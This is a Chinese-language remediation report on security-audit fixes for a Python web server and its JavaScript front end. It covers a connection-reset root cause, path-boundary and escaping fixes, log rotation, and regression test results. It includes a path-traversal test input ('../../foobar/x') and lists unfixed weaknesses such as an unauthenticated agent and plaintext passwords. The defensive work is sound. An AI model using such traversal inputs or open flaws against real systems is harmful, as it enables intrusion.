**根因**：`Handler` 没有设置 `protocol_version`，走 HTTP/1.0 —— 响应完就 `close()`。`do_POST` 在 401/403 早退时**从未读过请求体**，body 还留在内核接收缓冲里；此时 `close()` 会让 Windows 发 RST 而不是 FIN，客户端正在读的那段响应被丢掉。

**证据**
- 带 body 打未授权接口 400 次 → 中断 33~58 次；同一接口不带 body 400 次 → 中断 0 次。
- 把 `_drain_body()` 临时置空 200 次 → 中断 8 次（说明回归用例有鉴别力）。

**修复**（`app/server/server.py`）
- `Handler.timeout = 15`：`rfile.read` 不再无限挂住（慢速攻击）。
- `_json()` 出响应前调用 `_drain_body()`，把未读的 `Content-Length` 字节读掉；用 `_body_consumed` 标志避免重复读（`do_POST` 置 False，`_body()` 与上传路径读完后置 True，GET 路径缺省视为已消费，零影响）。
- drain 只在读取期间临时 `settimeout(0.3)`：长度正确的请求实测 0.5 ms 返回，声明长度却不发数据的请求最多占用线程 0.3 s。

**回归**：`tests/test_script_access.py::test_rejected_post_with_body_keeps_connection_usable`（连打 150 次必须全部 401）。

**验证**：修复后连续 14 次全量（221 项）全部通过，服务端 `Exception occurred` 0 次；修复前 8 次全量中出现 2 次该错误。

---

## 七、第二批修复（2026-12-10 16:40，按用户指定顺序）

用户指定顺序：L3 → L1 → L7 → M2 → M7+L2 → M6。全部在 `0.0.7.59` 打包状态之后修改，**未打包**。

| 项 | 位置 | 修法 | 回归 |
|---|---|---|---|
| **L3** | `server.py:1167` | `job = "j%d-%s" % (int(time.time()*1000), secrets.token_hex(3))`，同毫秒两次 start 不再覆盖同一 `JOBS` 条目 | 源码守卫 `test_job_id_has_random_suffix` |
| **L1** | `app.js:4021` | 删掉后定义的 `escHtml`（少转义单引号、靠函数提升覆盖前者），只留 3077 行那版 | `test_escHtml_defined_only_once` 断言全文只剩 1 处 |
| **L7** | `server.py:6060` | gzip 阈值从 `len(html)`（字符数）改为 `len(html_bytes)`（UTF-8 字节数），中文页不再卡在阈值附近误判 | `test_gzip_threshold_uses_byte_length` |
| **M2** | `hwctl.py:2860` | `SCRIPT` 越界判断从 `full.startswith(normpath(base))` 改为 `realpath + commonpath`，与 `server.py` 静态资源检查同口径；不同盘符时 `ValueError` 视为越界 | `PatchPathBoundaryTests`：`../../foobar/x` 必须报越界，`scripts/run.sh` 必须放行（有鉴别力） |
| **M7+L2** | `app.js:2392,2405,2565` | poll 从 `setInterval(300)` 改 `setTimeout` 链 + `busy` 标志 + `pollGen` 代次作废（在途请求返回后不再排下一拍）+ 后台降到 1s；日志从 `innerHTML +=` 改 `insertAdjacentHTML('beforeend', frag)`，超限按**整个子节点**删除而非 `slice(-100000)` 切字符串 | `ScriptPollAndLogTests` 4 项源码守卫；`index.html` 的 `app.js?v=395` 与 4 个测试的版本断言同步；`node --check` 通过 |
| **M6** | `server.py:1282,1313` | 新增 `_rotate_audit(target)`，把 `audit.log` 逐级 rename 成 `.1 … .5`（最老一份丢弃）；先按路径判大小并轮转、再打开文件写，避免持有 fd 时 rename 写进旧 inode；新文件首行仍写 `{"event":"rotation"}` | `AuditRotationTests`：小阈值下断言 `.1` 保留旧记录且新记录写进 `audit.log`；断言源码不再有截断写法 |

M7 的实现细节：

```js
function stopScriptPoll() {
  pollGen++;
  if (pollTimer) { clearTimeout(pollTimer); clearInterval(pollTimer); }
  pollTimer = null;
}
// tick 里：gen !== pollGen 直接 return；busy 时只排下一拍不并发；
// fetch 失败不终止轮询（finally 里释放 busy）；done 时 stopScriptPoll()；
// 结束排下一拍用 document.hidden ? 1000 : 300。
```

L2 的裁剪逻辑：从末尾往前累加 `textContent.length`，到 100000 就停，把前面的子节点整体 `removeChild`，不会切在 `<span style="color:#` 中间。

**测试基础设施修正**：`tests/test_audit_fixes.py` 新增 `load_hwctl()` 统一塞 `fcntl/termios/pty/pwd` 空桩——原 `ServerConcurrencyLimitTests` 依赖别的测试类先塞过桩，单独跑本文件时会 `ModuleNotFoundError`。

**回归**：

```
python -m unittest discover -s tests -t tests
Ran 249 tests in 38.680s
OK (skipped=2)
```

239 → 249（+10）。累计已修：H1、M1、M2、M4、M5、M6、M7、M8、L1、L3、L7。仍未修：M3（模块子命令未 quote）、L4（agent 无鉴权）、L5（gzip 快照与磁盘可能不一致）、L6（口令明文）、L8（失败计数按 IP）。
